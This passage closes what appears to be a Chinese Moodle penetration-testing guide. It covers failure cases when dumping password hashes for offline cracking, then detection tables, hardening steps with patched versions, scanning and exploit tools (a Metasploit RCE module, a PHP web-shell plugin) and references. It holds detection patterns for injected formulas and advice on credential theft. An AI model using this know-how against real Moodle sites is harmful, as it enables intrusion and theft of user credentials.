库名 `moodle`、表前缀 `mdl_` 和 mysql 路径都是示例；实际值来自 `config.php` 的 `$CFG->dbname`、`$CFG->prefix` 和服务器上的客户端路径。

### 9.2.3 条件与失败场景

- 数据库账号可能只允许应用访问特定库或表，未必能 `SELECT` 全表。
- 表前缀可配置，`mdl_` 不是固定值；库名也不一定叫 `moodle`。
- `password` 字段是哈希而非明文；先按 `$` 前缀识别格式（bcrypt `$2y$`、旧版 md5/sha1 加盐等），再选择对应的离线破解模式。
- MySQL 可能只监听本地套接字或使用不同的认证方式；按 `config.php` 的 `dbhost` 调整连接参数。
- 只读权限下仍可导出；无查询权限时，转回应用层账号枚举、配置泄露或其他凭据位置。

---

# 0x0A 防御与工具

## A.1 检测

| 检测点 | 方法 | 说明 |
|---|---|---|
| 版本元数据泄露 | 请求 `README.txt`、`lib/upgrade.txt`、`composer.lock`、behat feature，记录 200/403/404 | 200 表示可读；403 表示存在但被拒绝；404 表示不存在 |
| 插件安装 | 审计 `moodle/site:config` 的授予与插件安装事件，检查 `/blocks/`、`/mod/`、`/theme/`、`/auth/`、`/local/` 下新增目录 | 关注异常时间、异常组件名与代码目录哈希变化 |
| 计算题公式 | 检查 calculated question 的答案公式与 dataset 定义，关注 `->{`、`system`、`$_GET`、变量函数 | 结合题目创建日志与编辑者身份 |
| Google Drive 任意写 | 检查 `prepare_file()` 是否有 `clean_param(..., PARAM_FILE)`；监控 Drive 仓库下载中带 `../` 的文件名 | 未使用该仓库时直接禁用 |
| SSRF | 监控 Moodle 发出的、目标为 RFC1918、回环或 link-local 的出站请求 | 重点看 `calendar/import.php` 与文件选择器 URL 下载器 |
| WebFinger XSS | 检查 `report/loglive/classes/table_log.php` 是否用 `format_text(..., FORMAT_PLAIN)` 渲染描述 | 监控 `tool_moodlenet_verify_webfinger` 调用外部域名 |
| `.mbz` 路径穿越 | 恢复流程校验 `contenthash` 是否为 40 位小写 SHA-1 | 检查文件池中恢复出的异常文件 |
| 后利用 | 监控 Web 用户启动 `mysql` 客户端、读取 `config.php` 的行为 | 结合数据库审计日志发现批量导出 |

## A.2 加固

- 升级到修复版本：计算题公式注入修复于 4.4.2 / 4.3.6 / 4.2.9 / 4.1.12；IPv4-mapped IPv6 绕过修复于 5.2.2 / 5.1.6 / 5.0.9 / 4.5.13；`.mbz` 路径穿越修复于 5.2.1 / 5.1.5 / 5.0.8 / 4.5.12。
- Google Drive 仓库任意写：修复于 4.5.11 / 5.0.7 / 5.1.4；应用 `prepare_file()` 的 `clean_param($filename, PARAM_FILE)` 补丁（[Moodle 补丁 — Filename should be a name only](https://github.com/moodle/moodle/commit/fd20dcb0cdf6c91a6b8b0fc35c44d7c2ec78ea66)），并按官方公告确认影响版本。
- WebFinger XSS：更新到 4.5.2 / 4.4.6 / 4.3.10 / 4.1.16 或包含 `FORMAT_PLAIN` 修复的版本（[Moodle 补丁 — Format live-log descriptions as plain text](https://github.com/moodle/moodle/commit/b5e57653017da9d65a241909e05f5d3dfe17284d)），并确认 live-log 不再原样渲染描述。
- 收紧插件安装：仅授予必要账号 `moodle/site:config`，在受控维护窗口安装插件，定期比对代码目录哈希并移除未使用插件。
- 审查教师角色的题目能力：不需要 calculated questions 的站点应关闭该题型或限制创建权限。
- 禁用未使用的仓库（尤其是 Google Drive）；必须使用时保留系统 OAuth、限制 access-controlled link 的使用范围，并校验下载文件名。
- 对 Moodle 的出站流量做最小化：限制到内网、回环和 link-local 的访问，阻断元数据地址；云环境启用 IMDSv2。
- 限制 guest AJAX；不需要 MoodleNet 时关闭相关功能。
- 收紧课程备份恢复权限，并在代码层校验 `contenthash` 必须匹配 `^[a-f0-9]{40}$`。
- 保护 `config.php` 与 moodledata 的权限；数据库使用最小权限账号，怀疑泄露时轮换凭据。
- 在 Web 服务器层限制对 `README.txt`、`upgrade.txt`、`composer.lock`、behat feature 等版本元数据文件的访问；禁止在 moodledata 与上传目录执行 PHP。

## A.3 工具

- **droopescan**：Moodle 版本与插件指纹，项目见 [droopescan](https://github.com/SamJoan/droopescan)；用法见 2.1.1。
- **moodlescan**：版本产物与自带漏洞库扫描，项目见 [moodlescan](https://github.com/inc0d3/moodlescan)；用法见 2.1.1。
- **badmoodle**：level 2/3 的 404 指纹、哈希比较与插件/主题枚举；克隆命令见 2.1.1。
- **CMSmap**：通用 CMS 扫描器；安装与调用见 2.1.1。
- **curl**：手工枚举、SSRF 探测、AJAX 重放与元数据检查。
- **jq**：构造 Google Drive `files.update` 请求体，见 4.1.2。
- **Metasploit**：[exploit/linux/http/moodle_rce](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/moodle_rce.rb) 模块可自动化计算题 RCE。
- **Moodle_RCE**：由 `cmd` 参数控制的 PHP shell 插件，见 [Moodle_RCE](https://github.com/HoangKien1020/Moodle_RCE)。

## 参考资料

- [Moodle_RCE](https://github.com/HoangKien1020/Moodle_RCE) — 带 `cmd` 参数的 PHP shell 插件
- [RedTeam Pentesting — Exploiting a Remote Code Execution Vulnerability in Moodle](https://blog.redteam-pentesting.de/2024/moodle-rce/)
- [Quarkslab — Auditing Moodle's core hunting for logical bugs](https://blog.quarkslab.com/auditing-moodles-core-hunting-for-logical-bugs.html)
- [droopescan project](https://github.com/SamJoan/droopescan)
- [moodlescan project](https://github.com/inc0d3/moodlescan)
- [Moodle — Security announcements](https://moodle.org/security/)
- [MoodleDocs — Installing plugins](https://docs.moodle.org/en/Installing_plugins)
- [Snyk — Moodle package vulnerabilities](https://security.snyk.io/package/composer/moodle%2Fmoodle)
- [Moodle patch — Validate file record data on restore](https://github.com/moodle/moodle/commit/027897e061591f9b3a985a489d053773f8514246)
- [Moodle patch — Treat IPv4-mapped IPv6 addresses as IPv4](https://github.com/moodle/moodle/commit/415dd3776c1e23a77aa07a287a7bd8a1ab44323a)
- [Moodle patch — Filename in prepared file path should be a name only](https://github.com/moodle/moodle/commit/fd20dcb0cdf6c91a6b8b0fc35c44d7c2ec78ea66)
- [MoodleDocs — Google Drive repository](https://docs.moodle.org/503/en/Google_Drive_repository)
- [HeroDevs — Google Drive repository path traversal analysis](https://www.herodevs.com/vulnerability-directory/cve-2026-7275)
- [Google Drive API — files.update](https://developers.google.com/workspace/drive/api/reference/rest/v3/files/update)
- [Alvaro Balada — Moodle Stored XSS through live logs](https://nightbloodz.github.io/moodle-CVE-2025-26529/)
- [Moodle 4.4.5 MoodleNet WebFinger external API](https://raw.githubusercontent.com/moodle/moodle/v4.4.5/admin/tool/moodlenet/classes/external.php)
- [Moodle 4.4.5 MoodleNet profile manager](https://raw.githubusercontent.com/moodle/moodle/v4.4.5/admin/tool/moodlenet/classes/profile_manager.php)
- [Moodle patch — Format live-log descriptions as plain text](https://github.com/moodle/moodle/commit/b5e57653017da9d65a241909e05f5d3dfe17284d)
- [Rapid7 Metasploit 模块 — moodle_rce](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/moodle_rce.rb)（CVE-2024-43425）
